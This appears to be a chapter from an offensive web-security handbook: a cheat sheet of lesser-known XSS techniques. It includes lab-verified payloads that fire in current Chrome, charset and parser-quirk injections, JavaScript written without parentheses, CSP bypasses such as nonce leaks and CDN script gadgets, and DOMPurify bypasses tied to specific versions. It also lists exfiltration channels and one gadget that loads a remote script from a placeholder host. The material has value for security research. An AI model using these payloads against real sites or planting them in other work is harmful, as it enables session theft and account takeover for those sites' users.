# 14 · Underground — lesser-known tricks (CTF authors, researcher blogs, advisories)

Techniques that scanners, WAF rule sets and most hunters don't know yet. They come mostly from CTF
author writeups and researcher blogs from 2024–2026, plus DOMPurify advisories (sources at the bottom).
**LAB** = re-verified in current headless Chrome by `labs/xss/run` (case id given). Everything else
is a lead to test, not a fact. Browser behaviour changes: re-verify on the target's real browser.

## 0. What the lab proved (Dec 2026, Chrome stable)
| case | technique | result |
|---|---|---|
| u01 | ISO-2022-JP `ESC ( J` turns the server's `\"` into `¥"` → JS string breakout | **Chrome no longer auto-detects ISO-2022-JP from a lone escape** (charset stays windows-1252). Works only when the charset is ISO-2022-JP via an injected `<meta charset=iso-2022-jp>` (works even inside `<body>` if within the first 1024 bytes), a controllable `Content-Type` charset, or a BOM-less legacy page that already declares it |
| u02 | `'\nthrow onerror=alert,document.domain//` with `( ) ; \`` stripped | fires |
| u03 | JS string inside an inline `<svg><script>`: the server HTML-escapes `"` → `&quot;` gets DECODED in SVG script (foreign content) | fires with `"-alert(document.domain)-"` (the server's escaping is what makes it work) |
| u04 | `<script>…"<!--<script>"…</script>` puts the parser in *script-data double-escaped* state: the page's own `</script>` no longer closes it, so an attribute you can't break out of is still **inside the script** → `</script><script>alert(1)</script>` | fires (no `"` needed) |
| u05 | `<svg><a><animate attributeName=href values=javascript:alert(1) /><text>click</text></a></svg>` | fires on click; beats filters that look at `href=`/`src=` only |
| u06 | `<iframe srcdoc="<img src=x o&#110;error=parent.alert(1)>">` | fires; srcdoc is entity-decoded then parsed again, so the handler name is hidden from raw `on\w+=` regexes |
| u07 | `x<noscript><style></noscript><img src=x onerror=alert(1)></style></noscript>` through a DOMParser allow-list sanitizer → innerHTML | fires. **Gotchas:** (1) without the leading `x` the `<noscript>` is parsed into `<head>` and never mutates; (2) the attribute form `<p title="</noscript><img…>">` is **dead**: Chrome (and Safari 26) now escape `<` `>` in attribute values on serialization, which killed most attribute-based mXSS. Text inside rawtext elements (`style` etc.) is still serialized raw → the text-based forms live on |
| u08 | input reflected into a CSP header value (`report-uri …?src=INPUT`) → `x; script-src-elem 'unsafe-inline'` | fires: `script-src-elem` overrides `script-src 'none'` for `<script>` elements |
| u09 | JSON config endpoint reflecting a param unescaped + `Object.assign(window, cfg.window)` → inject `"window":{"location":"javascript:…"}` (a duplicate key, last one wins) | fires |

## A. Encoding / charset
- **ISO-2022-JP** (Sonar 2024). Preconditions: no charset in the header or meta (or one you can set). Escapes:
  `ESC ( B` = ASCII, `ESC ( J` = JIS X 0201 Roman (0x5C = `¥`, 0x7E = `‾`), `ESC $ @` / `ESC $ B` = 2-byte JIS X 0208.
  (1) JS context: `ESC(J` before a `\"` → the backslash becomes `¥` → the quote closes the string.
  (2) HTML context: `ESC$B` in one attribute, `ESC(B` in later text → the bytes in between are eaten as
  2-byte chars, swallowing a closing `"` → the next tag's attribute value becomes attribute NAMES →
  `onerror=…`. Chrome payload shape: `\x1b$B<style>\x1b(B<\x1b(Bimg src=x onerror=alert(1)></style>`.
  Charset priority: **BOM > Content-Type charset > meta**. A reflected value at the very start of a
  raw response can plant a UTF-16 BOM (`\xFE\xFF`).
- **Charset in a `data:` URL** for dangling markup when Chromium blocks `\n` in URLs:
  `<iframe src='data:text/html;charset=utf-16,…`.
- Server-side Unicode (chapter 13 C) plus `ſ`→`S` / `ı`→`I` / `K` (Kelvin)→`k` case mapping when the server
  upper/lowercases AFTER the filter.

## B. HTML parser quirks
- `<!--<script>` inside a script string → double-escaped state (u04). Hunt: any inline script
  containing `<!--` and `<script` in a string or comment (old ad and analytics snippets) — every
  injection after it is in script data until the second `</script>`.
- `<svg><script>` decodes entities (u03); `<math>` has no script element, so a dangling `<math>` makes a later
  `<script nonce>` an ordinary element → the nonce is no longer hidden from CSS/attribute leaks.
- `<style onload=alert(1)>` fires everywhere (including via innerHTML in Firefox, where `<svg onload>` doesn't).
- No closing `>` needed: `<style onload=alert(1) x=` (the next tag's `>` closes it) → beats `<[^>]*>` filters.
- **Detached innerHTML executes**: `document.createElement('p').innerHTML='<img src=x onerror=…>'`
  fires in Chrome even though the element is never appended. Hunt for "decode HTML entities" helpers
  (`el.innerHTML=s; return el.innerText`) used before `JSON.parse` on postMessage data.
- **Node flattening at depth 512** (Intigriti 0725): deeper nesting is flattened on reparse →
  a child escapes `<td>` → foster parenting hoists it ABOVE the table → clobber an id that must appear
  before the real element: `'<div>'.repeat(510)+'<table><tr><td><iframe id=target>'`. Trigger:
  any `x.innerHTML = x.innerHTML` round trip (common in "re-render" code).
- `</iframe>`, `</noembed>`, `</noframes>`, `</xmp>` inside attribute values — sanitizers' rawtext lists
  often miss some (DOMPurify CVE-2026-0540). Only useful where the attribute isn't re-escaped (see u07).

## C. JavaScript without ( ) ; ` (Gareth Heyes / Huli 2025)
- `throw onerror=alert,1` · `{onerror=alert}throw 1` · newline + throw after a string (u02).
- `onerror=eval;throw'=alert\x281\x29'` (Chrome: the message is `Uncaught=alert(1)` → valid code).
- Firefox: `throw onerror=eval,x=new Error,x.message='alert\x281\x29',x`.
- `TypeError.prototype.name='=/',0[onerror=eval]['/-alert(1)//']` (Chrome).
- `location='javascript:alert\x28document.domain\x29'` (a string escape, so no literal paren).
- `Function\`alert\x281\x29\`\`` (cooked template string decodes the escape).
- `location=name` with a `window.name` set cross-origin = an arbitrary-length payload from a tiny injection.

## D. CSP — the uncommon bypasses
- **Directive injection** (u08): input inside a CSP header value → append `; script-src-elem 'unsafe-inline'`
  (or `script-src-attr`) — later, more specific directives win. Inject `'unsafe-inline' /x.js` into a source list too.
- **PHP drops the CSP header**: >1000 query params (`?x&x&x…`, `max_input_vars` warning) or another early
  warning → "headers already sent" → `header('Content-Security-Policy…')` never sent. Same trick puts
  the page in **quirks mode**, where same-origin stylesheets load with a wrong MIME → reflected 404 text as CSS (arkark 2025).
- **Nonce leak + disk-cache replay** (Jorian 2025): CSS injection leaks the nonce
  (`script[nonce]` is hidden only for HEADER CSP; a meta CSP's `content` or a meta-CSP page's nonce is matchable;
  `*{display:block}` + 3-gram `script[nonce*=abc]{--abc:url(/l/abc)}` then merge). Then: hold a
  `window.open` reference (disables bfcache) → navigate back → page restored from **disk cache with the old
  nonce** while the injected content (fetched separately, e.g. `/profile`) is fresh. Login CSRF swaps the payload.
- **Readable nonce property**: `el.nonce` works from JS even though the attribute reads empty → a script
  gadget can create `<script nonce=…>` (joaxcar, reCAPTCHA-hosted AngularJS gadget on `google.com/recaptcha/`):
  `<img src=x ng-on-error='d=$event.target.ownerDocument;s=d.createElement("script");s.src="//X/x.js";s.nonce=d.querySelector("[nonce]").nonce;d.body.appendChild(s)'>`
- **Socket.IO polling as a script gadget**: `/socket.io/?EIO=4&transport=polling&sid=…` is text/plain without
  nosniff and reflects an invalid namespace: POST `40/alert(origin),` then load that URL as `<script src>`
  (inside `<iframe srcdoc>` when the injection is via innerHTML). Any `'self'` CSP with Socket.IO = check it.
- **Nested CRLF response splitting** into a same-origin script URL (ctbb 2025); `$._evalUrl` (jQuery) re-executes fetched HTML.
- **`unpkg.com` / `cdn.jsdelivr.net` sval gadget**: `<script src=https://unpkg.com/csp-bypass@1.0.2/dist/sval-classic.js></script><br csp="alert(1)">`.
- CSP belongs to the document that **performs** an action, not the target frame: innerHTML/srcdoc writes into a
  same-origin frame WITHOUT CSP execute there (joaxcar 2025). Look for a no-CSP same-origin page (error page, static file, legacy path).
- Exfil when `connect-src` is strict: top-level navigation, `<meta http-equiv=refresh>` (CSP doesn't block it),
  WebRTC `stun:`/`turn:` DNS, `window.name` + `<base target>`, New Relic/analytics endpoints already allow-listed.

## E. Sanitizer state of the art (DOMPurify, 2024–2026 advisories)
Check the version (`DOMPurify.version`) and the CONFIG — most 2026 bugs are config-dependent:
- `<selectedcontent>` re-clone (3.4.4, fixed 3.4.5, default config): the browser copies the selected `<option>`'s
  markup into `<button><selectedcontent>` AFTER sanitizing.
- Prototype pollution → `CUSTOM_ELEMENT_HANDLING` fallback: `Object.prototype.tagNameCheck=/.*/;
  Object.prototype.attributeNameCheck=/.*/` then `<x-x autofocus tabindex=0 onfocus=alert(1)>` (3.0.1–3.3.3).
  Chain with ANY client-side PP source (chapter 11).
- `ADD_TAGS`/`ADD_ATTR` given as a FUNCTION: bypasses `FORBID_TAGS` and skips URI validation (2026).
- `SAFE_FOR_TEMPLATES`: expressions split across nodes reassemble on reparse (nested `<form>`, orphan end tags,
  `<template>` content, shadow roots) → `{{…}}` CSTI after "sanitizing".
- `IN_PLACE` / DOM-node input / cross-realm nodes: many 2026 Low/Moderate bugs — if the app sanitizes a live node, test.
- `PARSER_MEDIA_TYPE: application/xhtml+xml`: `data-x:href` namespace prefix trick (Slonser), SMIL `attributeName=href` guard skipped.
- Safari ≤ 25: `<animateTransform attributeName=href values="x;javascript:alert(1)">` (mizu 2026, ≤ 3.2.6).
- Hooks that remove nodes leave handlers armed on detached subtrees.
Non-DOMPurify sanitizers (server-side: bleach, sanitize-html, HtmlSanitizer, java-html-sanitizer, Loofah) parse with a
DIFFERENT parser than the browser → u07-style rawtext/namespace differentials are the first thing to try.

## F. Framework & app gadgets
- HTMX: `<img src=x hx-on:error="alert(1)">`, `data-hx-on:error` (passes DOMPurify `data-*`), `hx-trigger` expression injection.
- AngularJS directives in ATTRIBUTE/CLASS form when `{{` is filtered: `<x ng-init="constructor.constructor('alert(1)')()">`,
  `data-ng-init`, `class="ng-init:constructor.constructor('alert(1)')()"`.
- jQuery: `$(location.hash)` is fixed only when the selector starts with `#`; `$(\`h2:contains(${hash})\`)` is still HTML.
- `Object.assign(window|document|config, userJSON)`, `$.extend(true, …)`, lodash `_.merge/_.set/_.get` with user keys →
  set `location`, `innerHTML`, `src` (u09). postMessage uses structured clone → **self-referencing objects** are allowed
  (`p.base.reqBody=p.base`) to defeat "copy into a sub-object" mappers (joaxcar 2025).
- Vega (≤ CVE-2025-59840) and other expression sandboxes: toString/valueOf coercion gadget chains (chapter 11).
- "Under the Beamer" (mizu 2025): Chromium HTMLCollection clobbering + a library that removes a node → an escaping
  function becomes `undefined` at runtime → raw sink.

## G. Delivery & persistence
- **Cookie path scoping** beats a server that resets a cookie on login: set from a sibling-subdomain XSS
  `lang=PAYLOAD; domain=.target.com; path=/signup` on a page that does NOT reset it (elmahdi 2025).
- Multiple tabs (`window.open`) keep a payload alive while the victim/bot navigates; `fetchLater` chains (≤ 299 s each) after close.
- Credentialless iframes for self-XSS (chapter 13 E).

## H. Leads to read when the target matches (2025 top-10 / nominations)
Fontleak (ligature font + container queries text exfil, adragos.ro/fontleak) · SVG-filter clickjacking (lyra.horse 2025) ·
DOM-based extension clickjacking (password-manager autofill) · Next.js "Eclipse" cache race → stored XSS
(zhero) · Astro forwarded-header + WHATWG URL quirks → cache XSS · Mintlify cross-tenant asset path traversal →
XSS on customer domains (kibty.town) · Permission hijacking via embedded support widgets (albertofdr) ·
New Relic custom events as a CSP `connect-src` exfil channel (ctbb).

## Sources
sonarsource.com/blog/encoding-differentials-why-charset-matters · book.jorianwoltjer.com (XSS, HTML injection, CSP) ·
jorianwoltjer.com/blog/p/research/nonce-csp-bypass-using-disk-cache · jorianwoltjer.com/blog/p/ctf/intigriti-xss-challenge/0725 ·
blog.huli.tw/2025/09/15/en/xss-without-semicolon-and-parentheses · joaxcar.com/blog (2024-02-19, 2025-12-02) ·
blog.slonser.info (dirty-namespace, make-self-xss-great-again) · mizu.re (smil-animatetransform-safari, under-the-beamer) ·
github.com/cure53/DOMPurify wiki "Attack Classes & Bypass History" + security advisories ·
elmahdi4.wordpress.com 2025-09-26 · portswigger.net/research/top-10-web-hacking-techniques-of-2025.
